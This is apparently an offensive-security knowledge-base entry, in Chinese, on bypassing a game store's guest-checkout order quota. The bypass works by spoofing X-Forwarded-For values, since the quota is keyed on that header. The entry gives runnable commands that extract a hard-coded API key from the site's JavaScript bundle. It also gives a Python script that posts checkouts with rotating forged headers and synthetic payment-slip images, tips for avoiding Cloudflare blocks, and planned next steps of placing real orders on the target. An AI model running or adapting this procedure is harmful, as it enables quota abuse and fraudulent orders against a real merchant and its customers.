# hsagamestore 游客下单配额门以 X-Forwarded-For 值为分桶键 → 伪造头切换配额桶绕过下单限额

## 一句话

`POST /api/guest/checkout` 前置的「下单配额门」（固定文案 `❌ Order တင်ခွင့် ပိတ်ထားပါသည်`）以**客户端可控的 `X-Forwarded-For` 字符串字面量**为计数键：

- 同一物理出口 IP 下，XFF = 某个已打满的值 → 恒被拦（101B）；
- 换成任意其他值 → 恒放行到下一道价格校验（137B）。

⇒ 攻击者每发换一个 XFF 值，即可无限化「每 IP 下单名额」。

## 与既有条目 kb#1025 的关系（重要修正）

kb#1025（游客下单去重键不含调用者身份）曾据「换出口复投仍回 QUOTA」推断「配额按出口 IP 判定」。
本条目用**同一出口、同一 Session、仅改 XFF** 的对照实验推翻了该推断：

> **配额键是 XFF 头值本身，不是出口 IP。**

1025 当时「换 IP 仍 QUOTA」是因为没换 XFF，落进了同一个桶；其正文中「换 IP 无法用来测该维度」的表述应改读为「换出口不换 XFF 不会换桶」。

## 前置条件

1. 无需账号、Cookie、Authorization；只需前端主包明文硬编码的 64 位 `X-API-Key`（**步骤 0 现取，随构建轮换，勿抄死值**）。
2. 一个**条目级** `sku`：从 `/api/products/{game_code}` 取，`sku` 与 `game_code` 是两个独立字段，不要用目录名猜。
3. 一张能过 slip 版式校验的图片（900x1600 比例的程序合成回单 JPEG；**不要用真实银行数据**）。
4. 网络：建议走平台记录代理；直连常被 IP 级封禁（403 / Cloudflare error 1000）。

## 步骤 0：现取 key 与 sku

```bash
BASE=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 主包路径随构建变化，先定位再取
JS=$(curl -sS -A "$UA" "$BASE/" | grep -oE '/simg/[^"]*web2\.app\.[0-9a-f]+\.js' | head -1)
curl -sS -A "$UA" "$BASE$JS" -o app.js
K=$(grep -oE '[0-9a-f]{64}' app.js | head -1)          # 兜底：grep -oE 'API_KEY[^,;]{0,140}' app.js

# 条目级价格/库存/sku
curl -sS -A "$UA" -H "X-API-Key: $K" "$BASE/api/products/<game_code>"
# → {..., "price": 600, "stock": 387, "sku": "x2-<5位>"}
```

## 步骤 1–4：四步对照（顺序不能改）

```python
import io, requests
S = requests.Session()               # 全程同一个 Session：排掉会话差异
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
BASE, K = "https://<target>", "<步骤0现取的64位key>"
SKU, GAME, ITEM = "x2-<5位>", "<game_code>", "<item_name>"
PID = "<synthetic_player_id>"       # 合成值，不要用真实他人账号

def exit_ip():
    r = S.get(f"{BASE}/api/via", params={"p": "x"}, timeout=20)
    return r.status_code, len(r.content), r.json().get("ip")

def probe(xff, n=6):
    """price_mmk=1 错价探针：不产生订单码，只用来定位 gate 停在哪一道"""
    for _ in range(n):
        r = S.post(f"{BASE}/api/guest/checkout",
                   headers={"User-Agent": UA, "X-API-Key": K, "X-Forwarded-For": xff},
                   data={"sku": SKU, "game_code": GAME, "item_name": ITEM, "quantity": "1",
                         "price_mmk": "1", "player_id": PID, "zone_id": "",
                         "ign": f"Email: {PID}", "contact": "", "pay_method": "kpay"},
                   files={"slip": ("s.jpg", io.BytesIO(open("slip_synth.jpg", "rb").read()), "image/jpeg")},
                   timeout=30)
        print(xff, r.status_code, len(r.content), r.text[:110])

print("exit before:", exit_ip())
probe("203.0.113.77", 6)      # 已打满的哨兵桶 → 期望 6/6 = 101B QUOTA
print("exit mid  :", exit_ip())
probe("8.8.8.8", 6)           # 新桶          → 期望 6/6 = 137B PRICE_PASS
print("exit after:", exit_ip())
```

判据只看 `(status, len(content))`：

| status / 字节 | 含义 | 说明 |
|---|---|---|
| 200 / 101 | `QUOTA` | 配额门拦截，文案 `❌ Order တင်ခွင့် ပိတ်ထားပါသည်` |
| 200 / 137 | `PRICE_PASS` | **已越过配额门**，被价格校验拦（`❌ ဈေးနှုန်း မကိုက်ညီပါ။ Page ကို Refresh လုပ်ပါ`） |
| 200 / 147 | `PRICE_QUERY_FAIL` | 价格查询失败，通常是 sku 形态错 |
| 200 / 190 | `SLIP_FAIL` | slip 版式未过 |
| 403 / 760 | `CF_1000` | Cloudflare 拦，不是业务响应 |

## 值特异性矩阵（排除「按网段/私网段规则」的替代解释）

以下取值全部返回 **137B PRICE_PASS**，说明分桶完全按**字符串字面量**，不做网段归一：

```
203.0.113.79                     # 与恒拦值 .77 同 /24
198.51.100.88
10.0.0.1
192.168.1.5
127.0.0.1
""                               # 空串
"not-an-ip"                      # 非 IP
"1.2.3.4"
"203.0.113.9, 203.0.113.10"      # 多值逗号串
```

反过来：`203.0.113.77` 之所以恒 QUOTA，是因为本轮早期探测把这**一个字符串桶**打满了 —— 这也正好反证「桶以该字符串为键」。

## 必做的反证（缺一不可）

1. **出口恒定**：每步前后 `GET /api/via?p=x` 都要返回同一 IP（本例全程 68.202.178.83）。出口一变，实验作废。
2. **四态可区分**：随机路径 `404/22B {"detail":"Not Found"}`；不带 `X-API-Key` `403/50B {"detail":"Access Denied. Invalid Authorization."}`。
3. **接缝**：`/api/via` 是业务层反射端点，**不读**任何客户端 IP 头；配额中间件却读 `X-Forwarded-For` —— 两者口径不一致才是本漏洞的成因。可用「带 XFF 打 /api/via，看 ip 字段是否变化」验证这一点（应不变）。

## 证伪条件（任一条成立则本结论不成立）

1. 固定同一 XFF 值在不同时刻 gate 随机跳变 → 属时间窗口而非值分桶。
2. 把 XFF 换成干净值后仍恒 QUOTA → 绕过不成立。
3. 同一出口、不同 XFF 得到相同 gate → 键是出口 IP 而非头值。
4. 回吐的 101/137 文案不固定、随请求随机 → 属网关伪造响应。

实测中 1/2/3 均被 6/6 稳定结果排除。

## 危害上限（如实标注，勿夸大）

- 本轮**未执行**「干净 XFF + 真实库价」的建单步骤，故**未取得任何 order_code 或礼品卡 Redeem Code**。
- 更关键：实测「完全不带头」同样返回 137B PRICE_PASS ⇒ 该配额门对无头请求本身就不构成硬墙。
- 因此本项成立的是 **「配额键可被客户端伪造头切换」**，不等于「已获得商品」。它的实际价值是：
  - 让任何依赖该配额门做防刷/防超卖的业务约束失效；
  - 与 kb#1025（订单码泄露）、kb#899（后台页明文 key/契约）等组合时，可把「每 IP 只能试 N 单」变成「无限试」。

## 常见失败原因

| 现象 | 原因 | 处置 |
|---|---|---|
| 恒 101B QUOTA | 你用的 XFF 就是这个桶的「已满」值 | 换一个值 —— 这本身即结论 |
| 恒 190B | slip 版式未过 | 用 900x1600 比例合成回单，勿用真实银行数据 |
| 恒 147B | sku 形态错、价格查询失败 | 回步骤 0 现取条目级 sku |
| 403 / 760B | Cloudflare error 1000 | 检查 UA、频率、是否走了记录代理 |
| 403 / 50B | 没带或带错 X-API-Key | 回步骤 0 现取（key 随构建轮换） |
| 两个 XFF 得同一 gate | 该版本未按 XFF 分桶 | 本打法不适用，键可能是出口 IP 或时间窗口 |

## 未完成项（下轮可直接接）

1. 全新建值（如 `91.199.212.10`）连发 10 次，观察是否随尝试次数翻转为 QUOTA → 可测出**每桶配额上限的具体数值**。
2. 「干净 XFF + 真实库价」建单，验证配额绕过是否能一路走到发卡（需评估对真实目标的下单影响后再做）。
3. 同族其他入口是否共享同一配额桶，未测。